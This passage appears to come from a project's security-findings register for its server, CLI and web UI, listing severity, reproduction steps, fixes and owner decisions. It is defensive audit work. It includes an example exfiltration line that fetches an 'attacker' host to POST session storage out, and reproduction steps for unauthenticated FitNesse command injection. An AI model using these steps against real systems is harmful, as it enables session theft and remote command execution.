- Note: the earlier failure of the slow readers test (`{200=3, 503=6}` where `{200=4, 503=5}` was expected) is reasoned, not proven, to be a place of the previous test which was not yet released; the test now waits for no place taken before and after each test and fails by name; 150 repetitions in one JVM were clean, with no before and after rate
- To close it: PeersTest: a bound several times larger or a count instead of a clock; EdsSlowReaderTest: drop the clock bound and keep the status codes and `running() > 0` if it flakes.
- 2026-12-10: the flood test of `PeersTest` failed in four of six whole runs of eds-core on this machine (12.8 to 20.5 s against the bound of 10 s), and it stops `./eds.sh build --test` before FitNesse and the flow step. Fixed on `iteration/round-9` (dd8bc3fc: the bound is one for a stall, 120 s): the class ran green, 32 of 32, and so did the whole build with tests on 2026-12-10 (`./eds.sh build --test --no-sonar` at ef43fb44, exit 0). The second half of the row (EdsSlowReaderTest) is untouched, so the row stays for it

#### CRYPTO-9 / R6-BBOX-8: Download token is a bearer secret in the URL query, valid 60 minutes by default

- Severity: Info
- Status: Partly (69da6e0b); rest: see details
- Relevance: Accept
- Where: managers/MediaManager.java downloadToken/openDownloadToken, services/DataService (content?token)
- Reproduction: A token from POST /data/{id}/token opens GET /data/{id}/content?token=... for anyone holding the URL.
- To close it: A shorter default lifetime and the token kept out of request logs
- Owner decision: download tokens: session-bound variant enough, or per-token key (schema change)?

#### INPUT-10 / R2-HTTP-9 / R5-HTTP-10 / R6-BBOX-12 / R8-BBOX-11: The OpenAPI document is public, and the management port answers the health detail (database product, driver errors with host and port) to anyone who can reach it

- Severity: Info
- Status: Partly (bd227413: the anonymous `/version` answers the version and `persistent`, not the database or the ceiling, which need a Session; the contract declares no `Authorization` header); rest: the full OpenAPI document, and the health detail of the management port
- Relevance: Owner decision
- Where: POST /api/v1/version (VersionService), GET /api/v1/openapi.json
- Reproduction: curl -XPOST -H 'content-type: application/json' -d '{}' <stone>/api/v1/version returns version, database kind, persistence and storage ceiling.
- To close it: Drop database/persistent/storageCeiling for anonymous callers, or accept for clients
- Owner decision: anonymous POST /version information (version, database kind, storage ceiling)

#### INPUT-12 / R5-FEAT-9 / R5-BBOX-9 / R8-BBOX-12: Assorted API behaviour which differs from the documentation

- Severity: Info
- Status: Open (documented: df437d17); two owner questions
- Relevance: Owner decision
- Where: MemberService invalidate, ProcessMemberManager, entry update, OpenAPI texts
- Reproduction: POST /members/invalidate ignored memberId and invalidated the caller; a kind change on PUT .../entries/{id} was ignored with a success message.
- To close it: Align the OpenAPI texts, refuse an entry kind change, decide (b) with a disable-account state
- Owner decision: (b) the last Trustee of a Circle cannot be deleted: a disable-account state?

#### AUTHZ4-10: Dense scripts (CJK) are refused below 15 code points regardless of their entropy

- Severity: Info
- Status: Partly (the estimator of Wave 2); rest: the owner's answer
- Relevance: Owner decision
- Where: EntropyVerifier.java:367, 650-663
- Reproduction: A random 12-hanzi passphrase (~150 bits) is refused as too short.
- To close it: Document it, or weight the length by script
- Owner decision: dense scripts cost 10 bits per symbol, false refusals near the floor (the owner backlog)

#### R6-HTTP-8b: The thumbnail path takes an upper-case path id raw and answers "could not be found" where the content path finds the object (the upload and the processing of a Data Object lower-case it since 2026-12-08; the unread body of a refused upload is R8-HTTP-11)

- Severity: Info
- Status: Open
- Relevance: Fix if cheap
- Where: ShareBean.storeThumbnail and MediaManager.findDataObject take the upper-case path id raw (the content path lower-cases it)
- Not run: whether the body of an upload which is refused before it is read is read or discarded; that is R8-HTTP-11 (accepted), a run beside HTTP4-4 would show a cost
- To close it: lower-case the id in the two thumbnail routes.

#### WEB-3: Session token (and the status keys of other stones) in web storage, readable by any script of the origin

- Severity: Low
- Status: Open **2026-12-13:** REVIEW_MISTRAL.md RUNE4 (Info) found the status-key half again (`stones.ts` :19-33, plain localStorage under `KEY + memberId`, read by us); it survives logout and restart. Close it names: sessionStorage, or seal under the account key and clear at logout. Not a new row.
- Relevance: Accept
- Where: eds-quarkus/src/main/webui/src/session.ts (sessionStorage eds.session)
- Reproduction: Set sessionStorage eds.session from outside and Rune starts logged in as that Member.
- To close it: Keep the token in memory (or an HttpOnly cookie); clear rune.stones.* on logout
- 2026-12-10: found again (R9-RUNE-10 i)

#### WEB-4 / R2-HTTP-10: CSP allows `connect-src https:` and has no Trusted Types or COOP, so a future XSS could exfiltrate everything

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: eds-quarkus/src/main/resources/application.properties (CSP header)
- Reproduction: An injected script can fetch('https://attacker/', {method:'POST', body: sessionStorage...}).
- To close it: Trusted Types, a user-set connect origin for the Stones window instead of https:, COOP same-origin
- Owner decision: Rune CSP connect-src https:; HSTS includeSubDomains/preload
- 2026-12-10: found again

#### AUTHZ4-8 / RUNE4-3: Rune's clearing of a copied recovery code can fail silently and wipes unrelated clipboard content

- Severity: Low
- Status: Partly (2192daf2); rest: where the browser has not granted reading the clipboard the close empties it anyway (a decision: the secret is the greater harm), and the invite link and the status key use the clipboard directly
- Relevance: Accept
- Where: webui/src/secret-clipboard.ts clear; components/recovery-code-dialog.ts
- Reproduction: Copy the recovery code and switch to another app; after 60 s writeText('') is refused without focus and the code stays on the clipboard.
- To close it: Retry on focus/visibilitychange while copied; clear only if readText still equals the secret; word the UI as tries to empty

#### CLI-2: Plain `http://` stone URLs to any host are accepted silently; the passphrase then crosses the network in clear

- Severity: Medium
- Status: Partly (002936da, 07b4599e); rest: T2-1, reduced not fixed (Tolk names the environment's proxy in the plain-http warning; the passphrase still goes through it)
- Relevance: Owner decision
- Where: eds-cli/internal/commands/stones.go normaliseURL, secureurl, agent
- Reproduction: tolk register stone x --url http://203.0.113.9 was accepted silently; the next login sent the passphrase in clear.
- To close it: Nothing more if the chain holds; the proxy for plain-http stones is decided (see T2-1: named, not removed)
- Owner decision: Tolk ProxyFromEnvironment for plain-http stones: answered 2026-12-07, name the proxy in the warning and document NO_PROXY (not 'no proxy for plain http'); TOLK_ALLOW_HTTP naming is still open
- 2026-12-10:  **2026-12-11 (T6f):** the warning now names HTTP_PROXY or http_proxy and NO_PROXY or no_proxy (German too); `tolk status` alone does not warn; the transport stays as the owner decided.

#### AUTHZ4-9: Tolk reads a group- or world-readable TOLK_PASSPHRASE_FILE with only a warning

- Severity: Low
- Status: Open (parked fix)
- Relevance: Owner decision
- Where: eds-cli/internal/service/access.go:106-137
- Reproduction: chmod 644 the TOLK_PASSPHRASE_FILE and run tolk: a warning is printed and the file is used.
- To close it: Refuse when mode & 0o077 != 0 unless an explicit override is set
- Owner decision: Tolk refuses an exposed TOLK_PASSPHRASE_FILE without override? (the owner backlog)

#### T2-1: Tolk sends the passphrase in clear through the proxy of the environment to a plain-http stone that is not on loopback

- Severity: Low
- Status: Partly (reduced, not fixed; owner, 2026-12-07: Tolk names the environment's proxy in the plain-http warning at register, `update --url` and once per `tolk login` (`accept` was deleted with T4, 2026-12-11); the agent keeps the environment of its start; NO_PROXY is documented); rest: the passphrase still goes through the proxy unless the user acts
- Relevance: Owner decision
- Where: eds-cli/internal/client/client.go:66-69; eds-cli/internal/ws/ws.go:202-250
- Reproduction: With HTTP_PROXY set, tolk login to a stone at http://<LAN address> (--insecure-http): the proxy receives POST .../members/login with the Base64 passphrase; loopback is left out.
- To close it: no proxy for http:// and ws:// stones (Transport.Proxy nil unless https, same in ws.dial), or at least name the proxy in the plain-http warning and document NO_PROXY
- Owner decision: answered 2026-12-07: name the proxy in the warning and document NO_PROXY; not 'no proxy for plain http'. The transport still uses the environment's proxy.
- 2026-12-10: see R9-TOLK-7 (b)

#### CLI-6: Tolk agent has no peer check; same-user processes get sessions and E2E account keys

- Severity: Info
- Status: Partly (002936da); rest: see details
- Relevance: Accept
- Where: eds-cli/internal/agent/agent.go, socket.go
- Reproduction: A process of the same user talks to the agent socket and gets sessions and account keys.
- To close it: Document the trust boundary (same user is trusted) or accept it
- 2026-12-10: the reviewer found a kernel check of the peer on Linux and macOS and none on Windows

#### R2-OPS-2: eds.sh fitnesse start runs FitNesse on every interface without authentication, which allows remote command execution as the developer

- Severity: Medium
- Status: Partly (f4b07f46); rest: OPS4-5
- Relevance: Accept
- Where: eds.sh (fitnesse start: java -jar fitnesse-standalone.jar -p); RUNNING.md FitNesse section
- Reproduction: From the LAN save a FitNesse page defining COMMAND_PATTERN, mark it a test and GET ?test: the command runs as the developer.
- To close it: Bind to loopback, require authentication, prefer command mode for suites, warn in RUNNING.md.

#### HTTP4-3 / OPS4-2: The nginx template spools any anonymous body up to 1100 MB to disk before the stone refuses it at 16 MiB

- Severity: Medium
- Status: Partly (e42c5585, 6cdf603a); rest: see details
- Relevance: Accept
- Where: accessories/podman/stone helpProxy (nginx server block)
- Reproduction: POST /api/v1/members/login through the nginx template with Content-Length 1153433600: nginx writes it to client_temp before the stone's 413.
- To close it: client_max_body_size 17m in location / and 1100m only for the content upload; client_body_timeout and limit_conn per address

#### OPS4-3: stone help masterkey tells every stone to run masterkey generate --next; each gets a different next MasterKey and all but one lock at the take-over

- Severity: Medium
- Status: Partly (fa5e8549, aa4c4c1d); rest: TOPIC6-6
- Relevance: Accept
- Where: accessories/podman/stone:601-611 helpMasterKey; MasterKey.java:832 "loads it: try again"
- Reproduction: Two stones on one database each run generate --next and restart, then north runs masterkey rotate: the other stone answers 591 "try again", then locks.
- To close it: Help: generate once and copy the file; rotate prints a fingerprint; server logs an ERROR when the NEXT row doesn't match the stone's next source

#### OPS3-2: FitNesse's replace responder writes pages without authentication despite the secure-write marks; COMMAND_PATTERN injection survives the lock-down

- Severity: Low
- Status: Partly (e96ce24a); rest: OPS4-5
- Relevance: Accept
- Where: eds.sh (fitnesse start); eds-testing/FitNesseRoot properties; RUNNING.md
- Reproduction: With FitNesse started as eds.sh does, GET /EDS?responder=replace&replacementString=<!define COMMAND_PATTERN ...> without credentials; the page is changed (200).
- To close it: Run suites in command mode, disable or gate every state-changing responder, add CSRF protection, document loopback-only use
- Owner decision: FitNesse guard needs javac+jar at start; which responders to remove

#### T2-2: ScriptsProxyTest checks four fixed files and narrow URL forms, and does not check the value of --noproxy

- Severity: Low
- Status: Partly (53e543f0); rest: see details
- Relevance: Accept
- Where: eds-core/src/test/.../ScriptsProxyTest.java:44-64
- Reproduction: A new script outside the four files with curl to localhost, or "curl -q --noproxy '*' url1; curl -s http://localhost/..." on one line, keeps the test green.
- To close it: scan all scripts/docs by glob, check each curl invocation on its own, fail instead of skipping in a full checkout

#### TOPIC6-3: 'readable only by its user' does not give the mode or the owner the container needs

- Severity: Low
- Status: Partly (aa4c4c1d); rest: NEW-10 **2026-12-13:** REVIEW_MISTRAL.md TOLKOPS4 (Low): `stone check` tests the mode of the MasterKey files but not their owner (stone :1394, :1407, find -perm only; read by us), so a root-owned 0600 `masterkey.next` passes and locks the stone at the take-over; this is the remainder named here (NEW-10).
- Relevance: Accept
- Where: accessories/podman/stone:604,1339-1340; RUNNING.md:272-274; MasterKeyManager.java:269-281
- Reproduction: A root-owned 0600 copy (sudo cp) of masterkey.next is unreadable in the keep-id container: the stone logs 'could not be read' and locks at the take-over; stone check sees nothing.
- To close it: write owner and mode 600 in help and RUNNING; optionally stone check flags a file not owned by $(id -u)

#### R6-BBOX-11: The storage ceiling does not know the disk: the default of 250 GiB is above a small volume, and PostgreSQL then fails everything

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: SchemaManager.java :157-173 (250 GiB when `eds.data.max.total.size` is 0); StandardSetting.STREAM_MAX_OBJECT_SIZE (1000 MiB); no per-Member quota; RUNNING.md :299, :330
- Reproduction: Would be confirmed by: a PostgreSQL volume smaller than 250 GiB, fill it with uploads of 1000 MiB. Not run.
- To close it: Ask for the volume size at `stone init`, or say in `help postgresql` that the ceiling must be set.
- 2026-12-10: and what the ceiling does not count: R9-FEAT-1

#### GATE-1: Grype's vulnerability database may be too old for the next gate runs: the one in use is of 2026-12-05 (3 days old on 2026-12-08) and Grype's default maximum age is 5 days (not verified), so after about 2026-12-10 every Grype scan of the SBOM step (Maven, Rune's npm, the images and Tolk) may refuse offline and fail the DoD, a failure which is no finding

- Severity: Low
- Status: Open
- Relevance: Fix if cheap
- Where: eds.sh (`sbomScan`); the database in use was built on 2026-12-05 (3 days old on 2026-12-08); Grype's default maximum age is 5 days (not verified)
- What: after about 2026-12-10 every Grype scan of the SBOM step (Maven, Rune's npm, the images and Tolk, not only Tolk) may refuse to scan offline and `fail` the DoD with "scan failed"; it is neither a finding nor a Tolk problem
- To close it: `grype db update` (network) before the DoD run of the release, or let the step say whether it is an old database or a finding.
- 2026-12-10: the date it names is today

#### R5-BBOX-13 / R8-BBOX-10: The scripts eds.sh and `stone` build JSON by string concatenation: an account name with a quote or backslash breaks the request

- Severity: Info
- Status: Open **2026-12-13:** REVIEW_MISTRAL.md (TOLKOPS1, Low, run by the reviewer) found it open at all four sites (eds.sh :1388, :1424; stone :1992, :2035: `printf` with `%s`, which we read again) and its guard wider than the row says: a TAB, a newline or any control character in the admin account (or the claim code) breaks the MasterKey request, answered "no answer from EDS (?)" at the claim and unlock moments; the guard (eds.sh :1337, :1381) refuses only quote and backslash. Reported and confirmed by us in the code; the run is the reviewer's. Close: build the body with `jq -n`, or refuse every character below 0x20 and DEL. Operations are on hold until Tolk is final (owner, 2026-12-13).
- Relevance: Accept
- Where: eds.sh ~1260 (`printf '{"accountName":"%s",...}' "${adminAccount}"`), `stone` (the same style for masterkey load); the claim code is checked for a quote or backslash, the account name apparently not
- Reproduction: Read only.
- To close it: Check the name against the name rule or build the JSON with jq or python.
